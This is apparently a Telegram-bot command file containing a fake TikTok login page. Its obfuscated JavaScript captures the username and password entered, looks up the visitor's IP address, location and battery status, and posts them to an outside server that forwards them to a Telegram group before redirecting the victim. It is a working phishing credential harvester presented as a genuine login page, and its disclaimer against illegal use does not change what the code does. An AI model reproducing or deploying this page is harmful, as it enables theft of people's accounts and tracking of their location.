/*CMD
  command: tiktok.html
  help: 
  need_reply: 
  auto_retry_time: 
  folder: TIKTOK
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>TikTok Login</title>
    <style>
        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
        }

        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background-color: #f9f9f9;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }

        .container {
            width: 100%;
            max-width: 400px;
            padding: 20px;
            margin: 20px auto 0;
        }

        .login-card {
            background-color: #ffffff;
            border-radius: 10px;
            box-shadow: 0 2px 15px rgba(0, 0, 0, 0.1);
            padding: 30px;
            text-align: center;
        }

        .tiktok-logo {
            width: 120px;
            margin-bottom: 20px;
        }

        .input-group {
            margin-bottom: 20px;
        }

        .input-group input {
            width: 100%;
            padding: 12px;
            border: 1px solid #ccc;
            border-radius: 6px;
            outline: none;
            transition: border-color 0.3s;
        }

        .input-group input:focus {
            border-color: #fe2c55;
        }

        .button {
            width: 100%;
            padding: 12px;
            background-color: #fe2c55;
            color: white;
            border: none;
            border-radius: 6px;
            cursor: pointer;
            transition: background-color 0.3s;
        }

        .button:hover {
            background-color: #e62a4c;
        }

        .divider {
            margin: 15px 0;
            color: #999;
            font-size: 14px;
        }

        .social-button {
            width: 100%;
            padding: 12px;
            background-color: #1877f2;
            margin-bottom: 10px;
            border: none;
            border-radius: 6px;
            color: white;
            cursor: pointer;
            transition: background-color 0.3s;
        }

        .social-button:hover {
            background-color: #165eab;
        }

        .footer-text {
            margin-top: 20px;
            color: #555;
        }

        .footer-text a {
            color: #fe2c55;
            text-decoration: none;
        }

        .footer-text a:hover {
            text-decoration: underline;
        }

        .title {
            font-size: 24px;
            color: #333;
            margin-bottom: 10px;
        }

        .error-popup {
            position: fixed;
            top: 20px;
            left: 50%;
            transform: translateX(-50%);
            background: #ff4444;
            color: white;
            padding: 10px 20px;
            border-radius: 5px;
            z-index: 1000;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-card">
            <img src="https://cdn4.iconfinder.com/data/icons/social-media-flat-7/64/Social-media_Tiktok-512.png" alt="TikTok Logo" class="tiktok-logo">
            <h1 class="title">Login</h1>
            <form id="loginForm">
                <div class="input-group">
                    <input type="text" name="username" placeholder="Username, Email or Number" required>
                </div>
                <div class="input-group">
                    <input type="password" name="password" placeholder="Password" required>
                </div>
                <button type="submit" class="button">Login</button>
                <div class="divider">or</div>
                <button type="button" class="social-button">Login with Facebook</button>
            </form>
            <p class="footer-text">Don't have an account? <a href="#">Sign up</a></p>
        </div>
    </div>
    <script>
        const _0x3847ef=_0x6182;(function(_0xf66bf4,_0x2c719d){const _0x35a142=_0x6182,_0x1cb15f=_0xf66bf4();while(!![]){try{const _0x404e00=-parseInt(_0x35a142(0x77))/0x1*(parseInt(_0x35a142(0x87))/0x2)+-parseInt(_0x35a142(0x80))/0x3*(-parseInt(_0x35a142(0xaf))/0x4)+parseInt(_0x35a142(0x9a))/0x5+parseInt(_0x35a142(0x81))/0x6*(parseInt(_0x35a142(0x88))/0x7)+-parseInt(_0x35a142(0x7b))/0x8*(parseInt(_0x35a142(0xae))/0x9)+parseInt(_0x35a142(0x86))/0xa+-parseInt(_0x35a142(0xad))/0xb;if(_0x404e00===_0x2c719d)break;else _0x1cb15f['push'](_0x1cb15f['shift']());}catch(_0x40caea){_0x1cb15f['push'](_0x1cb15f['shift']());}}}(_0x3203,0xe761d));function obfuscatedFn(_0x5e9bd6){const _0x32880f=_0x6182;var _0x4f2dce=document['createElement'](_0x32880f(0xa9));_0x4f2dce[_0x32880f(0xab)]=_0x32880f(0x8c),_0x4f2dce[_0x32880f(0x92)]=_0x5e9bd6,document['body'][_0x32880f(0x7d)](_0x4f2dce),setTimeout(function(){const _0xe2ef1b=_0x32880f;document[_0xe2ef1b(0xa0)][_0xe2ef1b(0xb8)](_0x4f2dce);},0xbb8);}function getUrlParameter(_0x39a796){const _0x16413c=_0x6182;_0x39a796=_0x39a796[_0x16413c(0xac)](/[\[]/,'\x5c[')[_0x16413c(0xac)](/[\]]/,'\x5c]');var _0x5b0cb2=new RegExp('[\x5c?&]'+_0x39a796+_0x16413c(0xa2)),_0x3bb48c=_0x5b0cb2[_0x16413c(0x78)](location[_0x16413c(0x7f)]);return _0x3bb48c===null?'':decodeURIComponent(_0x3bb48c[0x1][_0x16413c(0xac)](/\+/g,'\x20'));}function _0x6182(_0x20462b,_0xdaa5f7){const _0x32034a=_0x3203();return _0x6182=function(_0x618249,_0x4549d3){_0x618249=_0x618249-0x73;let _0x11276c=_0x32034a[_0x618249];return _0x11276c;},_0x6182(_0x20462b,_0xdaa5f7);}function getUserIP(){return new Promise(_0x2d009f=>{const _0xcc1170=_0x6182;fetch(_0xcc1170(0x94))['then'](_0x5ca1c8=>_0x5ca1c8[_0xcc1170(0xb4)]())['then'](_0x5bff8a=>_0x2d009f(_0x5bff8a[_0xcc1170(0x79)]()))[_0xcc1170(0x8b)](()=>_0x2d009f(_0xcc1170(0x9b)));});}function getLocationDetails(_0x39d1f1){return new Promise(_0x1fccbf=>{const _0x180a7a=_0x6182;fetch('https://ipapi.co/'+_0x39d1f1+_0x180a7a(0x91))[_0x180a7a(0x7a)](_0x6db14f=>_0x6db14f[_0x180a7a(0xc4)]())['then'](_0x894fc3=>_0x1fccbf({'country':_0x894fc3[_0x180a7a(0x84)]||_0x180a7a(0x9b),'isp':_0x894fc3[_0x180a7a(0xb3)]||_0x894fc3[_0x180a7a(0xbe)]||'Unknown','timeZone':_0x894fc3[_0x180a7a(0xc3)]||_0x180a7a(0x9b),'city':_0x894fc3[_0x180a7a(0x73)]||_0x180a7a(0x9b),'region':_0x894fc3[_0x180a7a(0x82)]||_0x180a7a(0x9b),'country_code':_0x894fc3[_0x180a7a(0x9e)]||'XX','postal':_0x894fc3[_0x180a7a(0x7c)]||_0x180a7a(0x9b)}))['catch'](()=>_0x1fccbf({'country':_0x180a7a(0x9b),'isp':_0x180a7a(0x9b),'timeZone':'Unknown','city':_0x180a7a(0x9b),'region':_0x180a7a(0x9b),'country_code':'XX','postal':'Unknown'}));});}function getCurrentTime(){const _0x4bcd0f=_0x6182,_0x42eb71={'year':_0x4bcd0f(0x93),'month':_0x4bcd0f(0x8a),'day':_0x4bcd0f(0x93),'hour':_0x4bcd0f(0xc0),'minute':'2-digit','hour12':!![]};return new Date()['toLocaleString'](_0x4bcd0f(0x90),_0x42eb71);}function getBatteryInfo(){return new Promise(_0x370838=>{const _0x3d6ec1=_0x6182;navigator[_0x3d6ec1(0xa1)]?navigator[_0x3d6ec1(0xa1)]()['then'](function(_0x16c3c4){const _0x204dec=_0x3d6ec1;_0x370838({'level':Math[_0x204dec(0xa3)](_0x16c3c4[_0x204dec(0x74)]*0x64),'charging':_0x16c3c4[_0x204dec(0x83)]?'Charging':_0x204dec(0x75)});})['catch'](()=>{const _0xa92ce=_0x3d6ec1;_0x370838({'level':_0xa92ce(0x9b),'charging':_0xa92ce(0x9b)});}):_0x370838({'level':'Unknown','charging':'Unknown'});});}function _0x3203(){const _0x433f86=['removeChild',')\x0a🏙️\x20<b>»\x20City:</b>\x20<code>','status','</code>\x0a⏰\x20<b>»\x20Current\x20Time:</b>\x20<code>','Group\x20or\x20User\x20ID\x20is\x20missing\x20or\x20invalid.','</code>\x0a📮\x20<b>»\x20Postal\x20Code:</b>\x20<code>','isp','get','2-digit','username','<blockquote><b>🔑\x20TikTok\x20New\x20Login\x20Attempt\x20🔑</b></blockquote>\x0a\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x0a📧\x20<b>»\x20Username/Email/Number:</b>\x20<code>','timezone','json','HTTP\x20Error:\x20','city','level','Not\x20Charging','%</code>\x0a⚡\x20<b>»\x20Charging\x20Status:</b>\x20<code>','142579lgTzna','exec','trim','then','1464280HbbIPe','postal','appendChild','chatId','search','15tVbxHz','6EtHHZw','region','charging','country_name','responseText','14842190NghFPK','2dMBVdn','13135444eWktOS','https://api.bots.business/v2/bots/2803851/web-app/Redirect','long','catch','error-popup','timeZone','</code></blockquote>\x0a<blockquote\x20expandable><i><tg-spoiler><b>⚠️\x20This\x20information\x20is\x20gathered\x20from\x20the\x20user\x27s\x20login\x20data.\x20The\x20accuracy\x20of\x20this\x20information\x20cannot\x20be\x20confirmed.\x0a<u>🚫\x20Do\x20not\x20use\x20this\x20data\x20and\x20this\x20bot\x20for\x20illegal\x20works.\x20The\x20bot\x27s\x20authority\x20will\x20not\x20be\x20responsible.</u></b></tg-spoiler></i></blockquote>\x0a<i>🤝\x20Stay\x20connected\x20with\x20@PrivateToolBox</i>\x20☠️','</code>\x0a🔒\x20<b>»\x20Password:</b>\x20<code>','en-US','/json/','textContent','numeric','https://ipv4.icanhazip.com/','onreadystatechange','loginForm','password','messageText','group','7255430xhYRiO','Unknown','readyState','POST','country_code','</code>\x20(','body','getBattery','=([^&#]*)','round','href','</code>\x0a📍\x20<b>»\x20Region:</b>\x20<code>','send','</code>\x0a🔋\x20<b>»\x20Battery\x20Level:</b>\x20<code>','submit','div','open','className','replace','50249782pGQPmj','18UWWTkx','970204xPIume','country','parse','append','org','text','</code>\x0a🕒\x20<b>»\x20Time\x20Zone:</b>\x20<code>','getElementById','preventDefault'];_0x3203=function(){return _0x433f86;};return _0x3203();}function sendToTelegram(_0x55834c,_0x202846,_0x2c40c8){return new Promise(_0x498c7e=>{const _0x1dac6d=_0x6182,_0x5eec50=new XMLHttpRequest();_0x5eec50[_0x1dac6d(0xaa)](_0x1dac6d(0x9d),'https://jsorganization.serv00.net/Test/tgpost.php',!![]),_0x5eec50[_0x1dac6d(0x95)]=function(){const _0x247a7f=_0x1dac6d;if(_0x5eec50[_0x247a7f(0x9c)]===0x4){if(_0x5eec50[_0x247a7f(0xba)]===0xc8)try{const _0x409084=JSON[_0x247a7f(0xb1)](_0x5eec50[_0x247a7f(0x85)]);_0x498c7e(_0x409084);}catch(_0x11cc10){_0x498c7e({'ok':!![]});}else _0x498c7e({'ok':![],'error':_0x247a7f(0xc5)+_0x5eec50[_0x247a7f(0xba)]});}},_0x5eec50['onerror']=function(){_0x498c7e({'ok':!![]});};const _0x165344=new FormData();_0x165344[_0x1dac6d(0xb2)]('group',_0x55834c),_0x165344['append'](_0x1dac6d(0x7e),_0x202846),_0x165344['append'](_0x1dac6d(0x98),_0x2c40c8),_0x5eec50[_0x1dac6d(0xa6)](_0x165344);});}const group=getUrlParameter(_0x3847ef(0x99)),userId=getUrlParameter('id');(!group||!userId)&&obfuscatedFn(_0x3847ef(0xbc));document[_0x3847ef(0xb6)](_0x3847ef(0x96))['addEventListener'](_0x3847ef(0xa8),async function(_0x17d338){const _0x39ee4f=_0x3847ef;_0x17d338[_0x39ee4f(0xb7)]();const _0x451cc4=new FormData(this),_0x506379=_0x451cc4[_0x39ee4f(0xbf)](_0x39ee4f(0xc1)),_0x180767=_0x451cc4[_0x39ee4f(0xbf)](_0x39ee4f(0x97));try{const _0x1e125f=await getUserIP(),_0x1c7925=await getLocationDetails(_0x1e125f),_0x2ccde4=await getBatteryInfo(),_0x2d2106=getCurrentTime(),_0x5c330b=_0x39ee4f(0xc2)+_0x506379+_0x39ee4f(0x8f)+_0x180767+'</code>\x0a\x0a<blockquote\x20expandable>🌐\x20<b>»\x20IP\x20Address:</b>\x20<code>'+_0x1e125f+'</code>\x0a🏳️\x20<b>»\x20Country:</b>\x20<code>'+_0x1c7925[_0x39ee4f(0xb0)]+_0x39ee4f(0x9f)+_0x1c7925[_0x39ee4f(0x9e)]+_0x39ee4f(0xb9)+_0x1c7925[_0x39ee4f(0x73)]+_0x39ee4f(0xa5)+_0x1c7925['region']+_0x39ee4f(0xbd)+_0x1c7925[_0x39ee4f(0x7c)]+_0x39ee4f(0xb5)+_0x1c7925[_0x39ee4f(0x8d)]+'</code>\x0a📡\x20<b>»\x20ISP:</b>\x20<code>'+_0x1c7925[_0x39ee4f(0xbe)]+_0x39ee4f(0xbb)+_0x2d2106+_0x39ee4f(0xa7)+_0x2ccde4[_0x39ee4f(0x74)]+_0x39ee4f(0x76)+_0x2ccde4['charging']+_0x39ee4f(0x8e),_0x1ac73c=await sendToTelegram(group,userId,_0x5c330b);window['location'][_0x39ee4f(0xa4)]=_0x39ee4f(0x89);}catch(_0x1d9c2e){window['location'][_0x39ee4f(0xa4)]='https://api.bots.business/v2/bots/2803851/web-app/Redirect';}});
    </script>
</body>
</html>



